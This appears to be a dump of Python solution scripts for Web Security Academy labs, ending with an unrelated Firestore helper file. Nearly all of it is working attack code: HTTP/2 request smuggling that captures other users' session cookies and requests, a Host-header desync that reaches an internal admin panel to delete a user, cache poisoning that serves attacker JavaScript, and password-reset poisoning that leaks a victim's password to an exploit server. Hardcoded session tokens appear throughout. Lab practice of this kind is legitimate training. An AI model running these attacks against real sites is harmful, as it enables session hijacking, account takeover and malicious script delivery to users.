LAB_HOST = "0a7900f2046bd81481eefcf5009f000d.web-security-academy.net"
SESSION = "padSeWNdSKzpn0yLOrt2XzVXnA8BlRTd"

def send_poison(crlf_body):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    stream_id = conn.get_next_available_stream_id()
    headers = [
        (":method", "POST"),
        (":path", "/"),
        (":scheme", "https"),
        (":authority", LAB_HOST),
        ("foo", "bar\r\nTransfer-Encoding: chunked"),
    ]
    conn.send_headers(stream_id, headers)
    conn.send_data(stream_id, crlf_body.encode(), end_stream=True)
    s.sendall(conn.data_to_send())

    body = b""
    status = None
    s.settimeout(6)
    try:
        while True:
            data = s.recv(65535)
            if not data:
                break
            events = conn.receive_data(data)
            s.sendall(conn.data_to_send())
            for event in events:
                if isinstance(event, ResponseReceived):
                    for name, value in event.headers:
                        if name == b":status":
                            status = value.decode()
                if isinstance(event, DataReceived):
                    body += event.data
                if isinstance(event, StreamEnded):
                    s.close()
                    return status, body
    except socket.timeout:
        pass
    s.close()
    return status, body

def check_history():
    import urllib.request
    req = urllib.request.Request(
        f"https://{LAB_HOST}/?search=x",
        headers={"Cookie": f"session={SESSION}"}
    )
    ctx = ssl.create_default_context()
    with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
        return resp.read().decode(errors="replace")

mode = sys.argv[1] if len(sys.argv) > 1 else "confirm"

if mode == "confirm":
    print("Confirming desync (expect alternating 200/404)...")
    for i in range(6):
        status, body = send_poison("0\r\n\r\nSMUGGLED")
        print(f"[{i}] status={status} len={len(body)}")
        time.sleep(0.5)

elif mode == "poison-once":
    smuggled = (
        f"0\r\n\r\n"
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Cookie: session={SESSION}\r\n"
        f"Content-Length: 950\r\n"
        f"\r\n"
        f"search=x"
    )
    status, body = send_poison(smuggled)
    print(f"status={status} len={len(body)}")
    print("Now wait ~15s then run: python3 h2crlf.py check")

elif mode == "check":
    html = check_history()
    matches = re.findall(r'GET .{0,400}', html)
    if matches:
        print("FOUND candidate stolen request lines:")
        for m in matches:
            print(m)
    else:
        print("No GET line found in search history yet. Snippet of recent-searches area:")
        idx = html.find("recent")
        print(html[idx-50:idx+500] if idx != -1 else html[:500])

elif mode == "loop":
    print("Looping poison + check every 16s. Ctrl+C to stop.")
    i = 0
    while True:
        smuggled = (
            f"0\r\n\r\n"
            f"POST / HTTP/1.1\r\n"
            f"Host: {LAB_HOST}\r\n"
            f"Cookie: session={SESSION}\r\n"
            f"Content-Length: 950\r\n"
            f"\r\n"
            f"search=x"
        )
        status, body = send_poison(smuggled)
        print(f"[{i}] poison status={status}")
        time.sleep(16)
        html = check_history()
        matches = re.findall(r'GET .{0,400}', html)
        if matches:
            print("FOUND:")
            for m in matches:
                print(m)
            break
        else:
            print(f"[{i}] no GET found yet, retrying")
        i += 1
```

===== h2te_poison.py =====
```
import h2.connection
import h2.events
import h2.config
import socket
import ssl
import time
import sys

HOST = "0a3600e603544a9f818ee478009500e6.web-security-academy.net"
PORT = 443

def new_connection():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.set_alpn_protocols(["h2"])
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    sock = socket.create_connection((HOST, PORT), timeout=10)
    ssock = ctx.wrap_socket(sock, server_hostname=HOST)
    conf = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=conf)
    conn.initiate_connection()
    ssock.sendall(conn.data_to_send())
    return conn, ssock

def send_request(conn, ssock, headers, body=None, timeout=6):
    stream_id = conn.get_next_available_stream_id()
    conn.send_headers(stream_id, headers, end_stream=(body is None))
    if body is not None:
        conn.send_data(stream_id, body, end_stream=True)
    ssock.sendall(conn.data_to_send())

    status = None
    resp_headers = []
    data = b""
    ended = False
    ssock.settimeout(timeout)
    deadline = time.time() + timeout
    try:
        while not ended and time.time() < deadline:
            raw = ssock.recv(65536)
            if not raw:
                break
            events = conn.receive_data(raw)
            for event in events:
                if isinstance(event, h2.events.ResponseReceived) and event.stream_id == stream_id:
                    resp_headers = event.headers
                    for k, v in resp_headers:
                        if k in (b":status", ":status"):
                            status = v if isinstance(v, str) else v.decode()
                elif isinstance(event, h2.events.DataReceived) and event.stream_id == stream_id:
                    data += event.data
                    conn.acknowledge_received_data(len(event.data), stream_id)
                elif isinstance(event, h2.events.StreamEnded) and event.stream_id == stream_id:
                    ended = True
            out = conn.data_to_send()
            if out:
                ssock.sendall(out)
    except socket.timeout:
        pass
    return status, resp_headers, data

def poison_request(conn, ssock):
    smuggled = (
        f"GET /x HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"\r\n"
    ).encode()
    headers = [
        (":method", "POST"),
        (":path", "/x"),
        (":scheme", "https"),
        (":authority", HOST),
        ("transfer-encoding", "chunked"),
    ]
    body = b"0\r\n\r\n" + smuggled
    return send_request(conn, ssock, headers, body=body)

def check_admin(cookie):
    conn, ssock = new_connection()
    headers = [
        (":method", "GET"),
        (":path", "/admin"),
        (":scheme", "https"),
        (":authority", HOST),
        ("cookie", f"session={cookie}"),
    ]
    status, resp_headers, data = send_request(conn, ssock, headers)
    ssock.close()
    return status, data.decode(errors="replace")

def delete_carlos(cookie):
    conn, ssock = new_connection()
    headers = [
        (":method", "GET"),
        (":path", "/admin/delete?username=carlos"),
        (":scheme", "https"),
        (":authority", HOST),
        ("cookie", f"session={cookie}"),
    ]
    status, resp_headers, data = send_request(conn, ssock, headers)
    ssock.close()
    return status, data.decode(errors="replace")

if __name__ == "__main__":
    max_rounds = 60
    requests_this_conn = 0
    conn, ssock = new_connection()
    captured_cookie = None

    print("Poisoning response queue - watching for anything other than 404...")
    for i in range(1, max_rounds + 1):
        if requests_this_conn >= 8:
            ssock.close()
            conn, ssock = new_connection()
            requests_this_conn = 0
            print(f"[round {i}] reconnected (fresh backend connection)")

        status, resp_headers, data = poison_request(conn, ssock)
        requests_this_conn += 1
        print(f"[round {i}] status={status} bytes={len(data)}")

        if status and status != "404":
            print(f"*** Non-404 response captured! status={status} ***")
            text = data.decode(errors="replace")
            print(text[:800])
            if status == "302":
                for k, v in resp_headers:
                    key = k if isinstance(k, str) else k.decode()
                    val = v if isinstance(v, str) else v.decode()
                    if key.lower() == "set-cookie" and "session=" in val:
                        captured_cookie = val.split("session=")[1].split(";")[0]
                        print(f"\n*** CAPTURED SESSION COOKIE: {captured_cookie} ***\n")
                if captured_cookie:
                    break

        time.sleep(5)

    ssock.close()

    if not captured_cookie:
        print("\nNo session captured in this run - re-run the script again.")
        sys.exit(0)

    print("Verifying admin access with captured cookie...")
    for attempt in range(1, 11):
        status, body = check_admin(captured_cookie)
        print(f"attempt {attempt}: /admin status={status}")
        if status == "200":
            print(body[:2000])
            break
        time.sleep(1)

    print("\nSending delete for carlos...")
    status, body = delete_carlos(captured_cookie)
    print(f"delete status={status}")
    print(body[:1500])

print("\n=== Re-checking /admin for solved banner ===")
status, body = check_admin(captured_cookie if 'captured_cookie' in dir() else None)
print(status)
print(body[:3000])
```

===== host_connstate_delete.py =====
```
import socket
import ssl

HOST = "0aab00090315e9808045f84e00c7009c.h1-web-security-academy.net"
PORT = 443

SESSION = "OUR7eQmLdTZXRfG5fqxwoLm6AfpJiGLv"
LAB = "47%7cMC0CFHCVD%2bF0Sny%2bh%2bqp%2bJNGauo9MuOyAhUAigOlMGXNzcxaSy%2bj0YY5cDSwytMOdKvc0LN0%2bvkY4z2BHC8kBrCxn13%2fg9BQ6xNjTuEdVvKLX8E16rgI4XRlXDj7I2hETVYIVbtEWPJMaQ4XI1enSNPWR%2b4Tmmx%2bwXe4Pls6Kb8mNojD0nT8"
CSRF = "u1JJxh1oD7SpHjwS3MjtoIGdGGEDCbiC"

cookie_header = f"Cookie: session={SESSION}; _lab={LAB}\r\n"

body = f"csrf={CSRF}&username=carlos"
body_bytes = body.encode()

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def recv_all(sock, read_timeout=5.0):
    sock.settimeout(read_timeout)
    data = b""
    try:
        while True:
            chunk = sock.recv(8192)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

req1 = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"{cookie_header}"
    f"Connection: keep-alive\r\n"
    f"\r\n"
).encode()

req2 = (
    f"POST /admin/delete HTTP/1.1\r\n"
    f"Host: 192.168.0.1\r\n"
    f"{cookie_header}"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(body_bytes)}\r\n"
    f"Connection: keep-alive\r\n"
    f"\r\n"
).encode() + body_bytes

sock = socket.create_connection((HOST, PORT))
ssock = ctx.wrap_socket(sock, server_hostname=HOST)
ssock.sendall(req1 + req2)

data = recv_all(ssock)
print(data.decode(errors="replace"))
```

===== host_connstate.py =====
```
import socket
import ssl
import re

HOST = "0aab00090315e9808045f84e00c7009c.h1-web-security-academy.net"
PORT = 443

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def recv_all(sock, read_timeout=3.0):
    sock.settimeout(read_timeout)
    data = b""
    try:
        while True:
            chunk = sock.recv(8192)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

# Step 1: throwaway GET / to harvest session + _lab cookies
sock0 = socket.create_connection((HOST, PORT))
ssock0 = ctx.wrap_socket(sock0, server_hostname=HOST)
req0 = f"GET / HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n".encode()
ssock0.sendall(req0)
resp0 = recv_all(ssock0, read_timeout=5.0).decode(errors="replace")
ssock0.close()

session = re.search(r"session=([^;]+);", resp0)
lab = re.search(r"_lab=([^;]+);", resp0)
session_val = session.group(1) if session else None
lab_val = lab.group(1) if lab else None
cookie_header = f"Cookie: session={session_val}; _lab={lab_val}\r\n"
print("Harvested cookies:")
print(cookie_header)

# Step 2: pipelined req1 (normal Host) + req2 (/admin, Host: 192.168.0.1), SAME cookies on both
req1 = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"{cookie_header}"
    f"Connection: keep-alive\r\n"
    f"\r\n"
).encode()

req2 = (
    f"GET /admin HTTP/1.1\r\n"
    f"Host: 192.168.0.1\r\n"
    f"{cookie_header}"
    f"Connection: keep-alive\r\n"
    f"\r\n"
).encode()

sock = socket.create_connection((HOST, PORT))
ssock = ctx.wrap_socket(sock, server_hostname=HOST)
ssock.sendall(req1 + req2)

data = recv_all(ssock, read_timeout=5.0)
print(data.decode(errors="replace"))
```

===== hostheader_lab6.py =====
```
import socket
import ssl
import time
import re
import requests
import http.client

LAB_HOST = "0ad4004f037ab6ba807103b700fa004f.h1-web-security-academy.net"
EXPLOIT_HOST = "exploit-0a6100080380b6df804802d70157009b.exploit-server.net"
PAYLOAD = "alert(document.cookie)"

def store_exploit_js():
    url = f"https://{EXPLOIT_HOST}/"
    data = {
        "urlIsHttps": "on",
        "responseFile": "/resources/js/tracking.js",
        "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\n",
        "responseBody": PAYLOAD,
        "formAction": "STORE",
    }
    r = requests.post(url, data=data, timeout=15)
    print(f"[exploit-server] store -> {r.status_code}")

def harvest_cookies():
    conn = http.client.HTTPSConnection(LAB_HOST, 443, timeout=15)
    conn.request("GET", "/")
    r = conn.getresponse()
    r.read()
    all_cookies = []
    if hasattr(r, "msg"):
        all_cookies = r.msg.get_all("Set-Cookie") or []
    names_vals = []
    for c in all_cookies:
        m = re.match(r"([^=]+)=([^;]+)", c)
        if m:
            names_vals.append(f"{m.group(1)}={m.group(2)}")
    cookie_header = "; ".join(names_vals)
    print(f"[cookies] {cookie_header}")
    conn.close()
    return cookie_header

def raw_request(host_target, second_host, path, cookie_header, cache_buster=None):
    full_path = path
    if cache_buster:
        sep = "&" if "?" in path else "?"
        full_path = f"{path}{sep}cb={cache_buster}"

    headers = f"GET {full_path} HTTP/1.1\r\n"
    headers += f"Host: {host_target}\r\n"
    headers += f"Host: {second_host}\r\n"
    if cookie_header:
        headers += f"Cookie: {cookie_header}\r\n"
    headers += "Connection: close\r\n\r\n"

    ctx = ssl.create_default_context()
    raw_sock = socket.create_connection((host_target, 443), timeout=15)
    sock = ctx.wrap_socket(raw_sock, server_hostname=host_target)
    sock.sendall(headers.encode())

    resp = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        resp += chunk
    sock.close()
    return resp.decode(errors="replace")

def is_poisoned(resp_text):
    return EXPLOIT_HOST in resp_text and "tracking.js" in resp_text

def get_status_line(resp_text):
    return resp_text.split("\r\n", 1)[0]

def poison_with_buster(cookie_header, max_attempts=15):
    cb = int(time.time())
    for i in range(max_attempts):
        resp = raw_request(LAB_HOST, EXPLOIT_HOST, "/", cookie_header, cache_buster=cb)
        status = get_status_line(resp)
        if is_poisoned(resp):
            print(f"[cache-buster test] poisoned after {i+1} attempt(s), cb={cb}, status={status}")
            return cb
        print(f"[cache-buster test] attempt {i+1}: {status} (not poisoned yet)")
        time.sleep(0.3)
    print("[cache-buster test] FAILED to poison - check Host header handling")
    return None

def poison_home_page(cookie_header, max_attempts=30):
    for i in range(max_attempts):
        resp = raw_request(LAB_HOST, EXPLOIT_HOST, "/", cookie_header)
        status = get_status_line(resp)
        if is_poisoned(resp):
            print(f"[home page] poisoned after {i+1} attempt(s), status={status}")
            return True
        time.sleep(0.3)
    print("[home page] FAILED to poison within attempt limit")
    return False

def verify_victim_view():
    conn = http.client.HTTPSConnection(LAB_HOST, 443, timeout=15)
    conn.request("GET", "/")
    r = conn.getresponse()
    body = r.read().decode(errors="replace")
    conn.close()
    hit = EXPLOIT_HOST in body
    print(f"[victim check] exploit domain present in home page: {hit}")
    return hit

if __name__ == "__main__":
    print("== Lab6: Web cache poisoning via ambiguous requests ==")
    store_exploit_js()
    time.sleep(1)

    cookie_header = harvest_cookies()

    cb = poison_with_buster(cookie_header)
    if cb is None:
        print("Stopping - cache buster poisoning didn't work even with cookies.")
        exit(1)

    if poison_home_page(cookie_header):
        verify_victim_view()
        print("\nLab should be solved - refresh the lab page in Burp's browser to confirm.")
    else:
        print("\nHome page poisoning didn't stick - rerun this script a few more times.")

def keep_poisoning(cookie_header, duration_seconds=180, interval=5):
    print(f"\n[sustain] re-poisoning every {interval}s for {duration_seconds}s to catch victim visit...")
    end = time.time() + duration_seconds
    attempt = 0
    while time.time() < end:
        attempt += 1
        resp = raw_request(LAB_HOST, EXPLOIT_HOST, "/", cookie_header)
        status = get_status_line(resp)
        poisoned = is_poisoned(resp)
        print(f"[sustain] attempt {attempt}: {status}, poisoned={poisoned}")
        time.sleep(interval)
```

===== hostheader_lab6_v2.py =====
```
import socket
import ssl
import time
import re
import requests
import http.client

LAB_HOST = "0ad4004f037ab6ba807103b700fa004f.h1-web-security-academy.net"
EXPLOIT_HOST = "exploit-0a6100080380b6df804802d70157009b.exploit-server.net"
PAYLOAD = "alert(document.cookie)"

def store_exploit_js():
    url = f"https://{EXPLOIT_HOST}/"
    data = {
        "urlIsHttps": "on",
        "responseFile": "/resources/js/tracking.js",
        "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: application/javascript; charset=utf-8",
        "responseBody": PAYLOAD,
        "formAction": "STORE",
    }
    r = requests.post(url, data=data, timeout=15)
    print(f"[exploit-server] store -> {r.status_code}")
    return r

def verify_exploit_stored():
    url = f"https://{EXPLOIT_HOST}/resources/js/tracking.js"
    r = requests.get(url, timeout=15)
    print(f"[exploit-server] GET /resources/js/tracking.js -> {r.status_code}")
    print(f"[exploit-server] body: {r.text[:200]!r}")
    return r.status_code == 200 and PAYLOAD in r.text

def harvest_cookies():
    conn = http.client.HTTPSConnection(LAB_HOST, 443, timeout=15)
    conn.request("GET", "/")
    r = conn.getresponse()
    r.read()
    all_cookies = r.msg.get_all("Set-Cookie") or []
    names_vals = []
    for c in all_cookies:
        m = re.match(r"([^=]+)=([^;]+)", c)
        if m:
            names_vals.append(f"{m.group(1)}={m.group(2)}")
    cookie_header = "; ".join(names_vals)
    print(f"[cookies] {cookie_header[:60]}...")
    conn.close()
    return cookie_header

def raw_request(host_target, second_host, path, cookie_header, cache_buster=None):
    full_path = path
    if cache_buster:
        sep = "&" if "?" in path else "?"
        full_path = f"{path}{sep}cb={cache_buster}"

    headers = f"GET {full_path} HTTP/1.1\r\n"
    headers += f"Host: {host_target}\r\n"
    headers += f"Host: {second_host}\r\n"
    if cookie_header:
        headers += f"Cookie: {cookie_header}\r\n"
    headers += "Connection: close\r\n\r\n"

    ctx = ssl.create_default_context()
    raw_sock = socket.create_connection((host_target, 443), timeout=15)
    sock = ctx.wrap_socket(raw_sock, server_hostname=host_target)
    sock.sendall(headers.encode())

    resp = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        resp += chunk
    sock.close()
    return resp.decode(errors="replace")

def is_poisoned(resp_text):
    return EXPLOIT_HOST in resp_text and "tracking.js" in resp_text

def get_status_line(resp_text):
    return resp_text.split("\r\n", 1)[0]

def check_lab_solved():
    r = requests.get(f"https://{LAB_HOST}/", timeout=15)
    if "is-solved" in r.text:
        return True
    if "is-notsolved" in r.text:
        return False
    return None

def poison_loop(cookie_header, duration_seconds=180, interval=4):
    print(f"\n[sustain] re-poisoning every {interval}s for {duration_seconds}s, checking lab status each round...")
    end = time.time() + duration_seconds
    attempt = 0
    while time.time() < end:
        attempt += 1
        resp = raw_request(LAB_HOST, EXPLOIT_HOST, "/", cookie_header)
        status = get_status_line(resp)
        poisoned = is_poisoned(resp)
        solved = check_lab_solved()
        print(f"[sustain] attempt {attempt}: {status}, poisoned={poisoned}, lab_solved={solved}")
        if solved:
            print("\n*** LAB SOLVED ***")
            return True
        time.sleep(interval)
    print("\n[sustain] time limit reached, lab not yet solved")
    return False

if __name__ == "__main__":
    print("== Lab6: Web cache poisoning via ambiguous requests (v2) ==")
    store_exploit_js()
    time.sleep(1)

    if not verify_exploit_stored():
        print("!!! Exploit file NOT actually stored/served correctly - fix responseHead/responseFile before continuing.")
        exit(1)
    print(">>> Exploit file confirmed live on exploit server.")

    cookie_header = harvest_cookies()
    poison_loop(cookie_header, duration_seconds=180, interval=4)
```

===== hostheader_lab7.py =====
```
import socket
import ssl
import re
import time
import urllib.parse
import requests

LAB_HOST = "0a8000fc041abe6d807b12f50002004d.web-security-academy.net"
EXPLOIT_HOST = "exploit-0af100170449be0b808f116e013800fe.exploit-server.net"

def get_csrf_and_cookies(path="/forgot-password"):
    r = requests.get(f"https://{LAB_HOST}{path}", timeout=15)
    cookies = "; ".join(f"{k}={v}" for k, v in r.cookies.get_dict().items())
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    csrf = m.group(1) if m else None
    print(f"[csrf] cookies={cookies[:50]}..., csrf={csrf}")
    return cookies, csrf

def raw_post_forgot_password(host_header_value, username, csrf, cookie_header):
    body = f"csrf={urllib.parse.quote(csrf)}&username={urllib.parse.quote(username)}"
    req = (
        f"POST /forgot-password HTTP/1.1\r\n"
        f"Host: {host_header_value}\r\n"
        f"Cookie: {cookie_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    )

    ctx = ssl.create_default_context()
    raw_sock = socket.create_connection((LAB_HOST, 443), timeout=15)
    sock = ctx.wrap_socket(raw_sock, server_hostname=LAB_HOST)
    sock.sendall(req.encode())

    resp = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        resp += chunk
    sock.close()
    return resp.decode(errors="replace")

def get_status_line(resp_text):
    return resp_text.split("\r\n", 1)[0]

def fetch_exploit_access_log():
    r = requests.get(f"https://{EXPLOIT_HOST}/", timeout=15)
    return r.text

def extract_password_from_log(log_html):
    for line in log_html.splitlines():
        if "/?/login" in line:
            print(f"[log candidate] {line.strip()[:300]}")
    decoded = urllib.parse.unquote_plus(log_html)
    m = re.search(r"new password:\s*([A-Za-z0-9]{6,})", decoded, re.IGNORECASE)
    if m:
        return m.group(1)
    return None

def try_login(username, password, cookie_header):
    r = requests.get(f"https://{LAB_HOST}/login", timeout=15)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    csrf = m.group(1) if m else None
    cookies = r.cookies.get_dict()
    data = {"csrf": csrf, "username": username, "password": password}
    resp = requests.post(f"https://{LAB_HOST}/login", data=data, cookies=cookies, allow_redirects=False, timeout=15)
    print(f"[login attempt] status={resp.status_code}, location={resp.headers.get('Location')}")
    return resp, cookies

def check_lab_solved():
    r = requests.get(f"https://{LAB_HOST}/", timeout=15)
    if "is-solved" in r.text:
        return True
    if "is-notsolved" in r.text:
        return False
    return None

if __name__ == "__main__":
    print("== Lab7: Password reset poisoning via dangling markup ==")

    cookie_header, csrf = get_csrf_and_cookies()
    if not csrf:
        print("!!! Could not find csrf token - inspect /forgot-password page manually.")
        exit(1)

    resp = raw_post_forgot_password(LAB_HOST, "wiener", csrf, cookie_header)
    print(f"[baseline reset] {get_status_line(resp)}")
    time.sleep(1)

    cookie_header2, csrf2 = get_csrf_and_cookies()
    port_host = f"{LAB_HOST}:1337"
    resp2 = raw_post_forgot_password(port_host, "wiener", csrf2, cookie_header2)
    print(f"[port test] {get_status_line(resp2)}")
    time.sleep(1)

    cookie_header3, csrf3 = get_csrf_and_cookies()
    payload_host = f"{LAB_HOST}:'<a href=\"//{EXPLOIT_HOST}/?"
    resp3 = raw_post_forgot_password(payload_host, "carlos", csrf3, cookie_header3)
    print(f"[dangling markup -> carlos] {get_status_line(resp3)}")

    print("\nWaiting a few seconds for the simulated antivirus/email-scanner to hit the exploit server...")
    time.sleep(6)

    log_html = fetch_exploit_access_log()
    password = extract_password_from_log(log_html)

    if not password:
        print("!!! Could not auto-extract password from access log. Printing raw log section for manual inspection:")
        for line in log_html.splitlines():
            if re.search(r'^\d+\.\d+\.\d+\.\d+', line.strip()):
                print(line)
        exit(1)

    print(f"\n>>> Extracted carlos's new password: {password}")

    resp, cookies = try_login("carlos", password, cookie_header3)
    time.sleep(1)

    solved = check_lab_solved()
    print(f"\nLab solved: {solved}")
```

===== hostheader_lab7_retry.py =====
```
import re
import time
import urllib.parse
import requests

LAB_HOST = "0a8000fc041abe6d807b12f50002004d.web-security-academy.net"
EXPLOIT_HOST = "exploit-0af100170449be0b808f116e013800fe.exploit-server.net"

def fetch_exploit_access_log():
    r = requests.get(f"https://{EXPLOIT_HOST}/", timeout=15)
    return r.text

def extract_password_from_log(log_html):
    decoded = urllib.parse.unquote_plus(log_html)
    m = re.search(r"new password:\s*([A-Za-z0-9]{6,})", decoded, re.IGNORECASE)
    if m:
        return m.group(1)
    return None

def try_login(username, password):
    r = requests.get(f"https://{LAB_HOST}/login", timeout=15)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    csrf = m.group(1) if m else None
    cookies = r.cookies.get_dict()
    data = {"csrf": csrf, "username": username, "password": password}
    resp = requests.post(f"https://{LAB_HOST}/login", data=data, cookies=cookies, allow_redirects=False, timeout=15)
    print(f"[login attempt] status={resp.status_code}, location={resp.headers.get('Location')}")
    return resp

def check_lab_solved():
    r = requests.get(f"https://{LAB_HOST}/", timeout=15)
    if "is-solved" in r.text:
        return True
    if "is-notsolved" in r.text:
        return False
    return None

if __name__ == "__main__":
    # try the password you already pulled manually first
    known_password = "zSEMJj7GJr"
    print(f"Trying known password {known_password} for carlos...")
    try_login("carlos", known_password)
    time.sleep(1)
    solved = check_lab_solved()
    print(f"Lab solved: {solved}")

    if solved:
        exit(0)

    # fallback: poll the log in case that password was wrong/stale
    print("\nFalling back to polling access log for up to 40s...")
    password = None
    for i in range(8):
        log_html = fetch_exploit_access_log()
        password = extract_password_from_log(log_html)
        if password:
            print(f"[poll {i}] found password: {password}")
            break
        print(f"[poll {i}] not found yet, waiting 5s...")
        time.sleep(5)

    if not password:
        print("!!! Still not found. Dumping log for manual inspection:")
        for line in log_html.splitlines():
            if "/?/login" in line:
                print(line.strip()[:300])
        exit(1)

    try_login("carlos", password)
    time.sleep(1)
    solved = check_lab_solved()
    print(f"\nLab solved: {solved}")
```

===== isolate_test2.py =====
```
import socket, ssl, collections

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)
smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)
tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)
chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)
requestB = (chopped.encode() + tail_bytes)

def send(payload, timeout=4):
    try:
        ctx = ssl.create_default_context()
        sock = socket.create_connection((HOST, PORT), timeout=5)
        s = ctx.wrap_socket(sock, server_hostname=HOST)
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception as e:
        return f"CONN_ERROR: {e}".encode()

print("Sending ONLY Request B, 20 times, one at a time, printing each result live:")
counts = collections.Counter()
for i in range(20):
    resp = send(requestB).decode(errors="replace")
    if "400 Bad Request" in resp:
        counts["400"] += 1
        tag = "400"
    elif "blog-list" in resp:
        counts["normal_homepage"] += 1
        tag = "normal"
    elif resp.strip() == "":
        counts["empty"] += 1
        tag = "empty"
    elif "CONN_ERROR" in resp:
        counts["conn_error"] += 1
        tag = "conn_error"
    else:
        counts["other"] += 1
        tag = "other"
    print(f"  [{i}] {tag}")
print("TOTALS:", counts)
```

===== isolate_test.py =====
```
import socket, ssl, collections

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)
smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)
tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)
chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)
requestB = (chopped.encode() + tail_bytes)

def send(payload, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((HOST, PORT), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=HOST)
    s.sendall(payload)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

print("Sending ONLY Request B, 30 times, NO Request A running at all:")
counts = collections.Counter()
for i in range(30):
    resp = send(requestB).decode(errors="replace")
    if "400 Bad Request" in resp:
        counts["400"] += 1
    elif "blog-list" in resp:
        counts["normal_homepage"] += 1
    elif resp.strip() == "":
        counts["empty"] += 1
    else:
        counts["other"] += 1
print(counts)
```

===== master_db.py =====
```
from google.cloud import firestore
import os

PROJECT_ID = "project-ae13e8cf-c398-4b90-af4"
db = firestore.Client(project=PROJECT_ID)

# --- KAI FUNCTIONS ---
def save_idea(idea, verdict, confidence, verification, reason):
    doc_ref = db.collection("ideas").document(idea[:1500])
    doc_ref.set({
        "idea": idea, "verdict": verdict, "confidence": confidence,
        "verification": verification, "reason": reason,
        "timestamp": firestore.SERVER_TIMESTAMP
    })

def find_past_verdict(idea):
    docs = db.collection("ideas").where("idea", "==", idea).limit(1).stream()
    for doc in docs: return doc.to_dict()
    return None

def count_similar(idea):
    docs = db.collection("ideas").where("idea", "==", idea).stream()
    return len(list(docs))

def get_all_ideas():
    docs = db.collection("ideas").order_by("timestamp", direction=firestore.Query.DESCENDING).stream()
    return [doc.to_dict() for doc in docs]

def get_worth_building():
    """FIXED: Now returns the actual list of ideas for the UI to loop over."""
    docs = db.collection("ideas").where("verdict", "==", "ACCEPT").order_by("timestamp", direction=firestore.Query.DESCENDING).stream()
    return [doc.to_dict() for doc in docs]

# --- WARDEN FUNCTIONS ---
def save_claim(idea, claim, status):
    doc_ref = db.collection("claims").document()
    doc_ref.set({
        "idea": idea, "claim": claim, "status": status,
        "timestamp": firestore.SERVER_TIMESTAMP
    })

def get_recent_claims(limit=15):
    docs = db.collection("claims").order_by("timestamp", direction=firestore.Query.DESCENDING).limit(limit).stream()
    return [doc.to_dict() for doc in docs]

# --- SHARED / SCANNER FUNCTIONS ---
def save_source(text, label=None):
    doc_ref = db.collection("sources").document()
    doc_ref.set({
        "label": label, "text": text,
        "timestamp": firestore.SERVER_TIMESTAMP
    })

def check_killed(idea):
    docs = db.collection("ideas").where("idea", "==", idea).limit(1).stream()
    for doc in docs: return True
    return False

def init_db(): pass
```

